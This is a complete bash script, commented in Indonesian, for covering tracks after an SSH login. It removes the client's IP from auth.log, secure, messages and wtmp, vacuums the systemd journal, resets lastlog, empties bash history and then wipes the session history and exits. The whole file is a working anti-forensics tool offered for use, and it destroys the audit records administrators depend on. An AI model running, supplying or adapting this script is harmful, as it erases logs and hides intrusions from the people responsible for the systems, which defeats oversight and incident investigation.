#!/bin/bash
# Nama File: .mega_clean.sh
# Deskripsi: Auto-detect OS & Wipe Traces (Ubuntu, RHEL/Fedora, Arch)

# --- 1. PROXY PRIVACY ---
# Matikan pencatatan history untuk sesi aktif ini
set +o history

# --- 2. IDENTIFIKASI OTOMATIS ---
# Deteksi IP Client dari koneksi SSH
MY_IP=$(echo $SSH_CLIENT | awk '{print $1}')
MY_USER=$(whoami)

if [ -z "$MY_IP" ]; then
    echo "Gagal mendeteksi IP. Pastikan kamu terhubung via SSH."
    exit 1
fi

echo "Mendeteksi OS dan membersihkan jejak untuk IP: $MY_IP..."

# --- 3. PEMBERSIHAN LOG TEKS (Keluarga Debian & Red Hat) ---
# Log SSH/Auth untuk Ubuntu/Debian
[ -f /var/log/auth.log ] && sed -i "/$MY_IP/d" /var/log/auth.log

# Log SSH/Auth untuk Fedora/RHEL/CentOS
[ -f /var/log/secure ] && sed -i "/$MY_IP/d" /var/log/secure

# Log pesan umum (General Messages)
[ -f /var/log/messages ] && sed -i "/$MY_IP/d" /var/log/messages

# --- 4. PEMBERSIHAN JOURNALD (Keluarga Arch & Distro Modern) ---
# Menghapus arsip log biner systemd journal
if command -v journalctl >/dev/null; then
    journalctl --vacuum-time=1s >/dev/null 2>&1
fi

# --- 5. PEMBERSIHAN LOG BINER (WTMP/LAST) ---
# Menghapus jejak dari perintah 'last'
if [ -f /var/log/wtmp ]; then
    if command -v utmpdump >/dev/null; then
        utmpdump /var/log/wtmp > /tmp/wtmp.txt
        sed -i "/$MY_IP/d" /tmp/wtmp.txt
        utmpdump -r /tmp/wtmp.txt > /var/log/wtmp
        rm -f /tmp/wtmp.txt
    else
        # Jika tool tidak ada, kosongkan total agar aman
        truncate -s 0 /var/log/wtmp
    fi
fi

# --- 6. PEMBERSIHAN AKHIR (History & Lastlog) ---
# Kosongkan info login terakhir user
lastlog -u $MY_USER -t 0 2>/dev/null
# Potong file history fisik
truncate -s 0 ~/.bash_history

echo "Pembersihan selesai secara menyeluruh."

# --- 7. SELF-DESTRUCT & LOGOUT ---
# Bersihkan memori history dan langsung keluar
history -c && history -w && exit
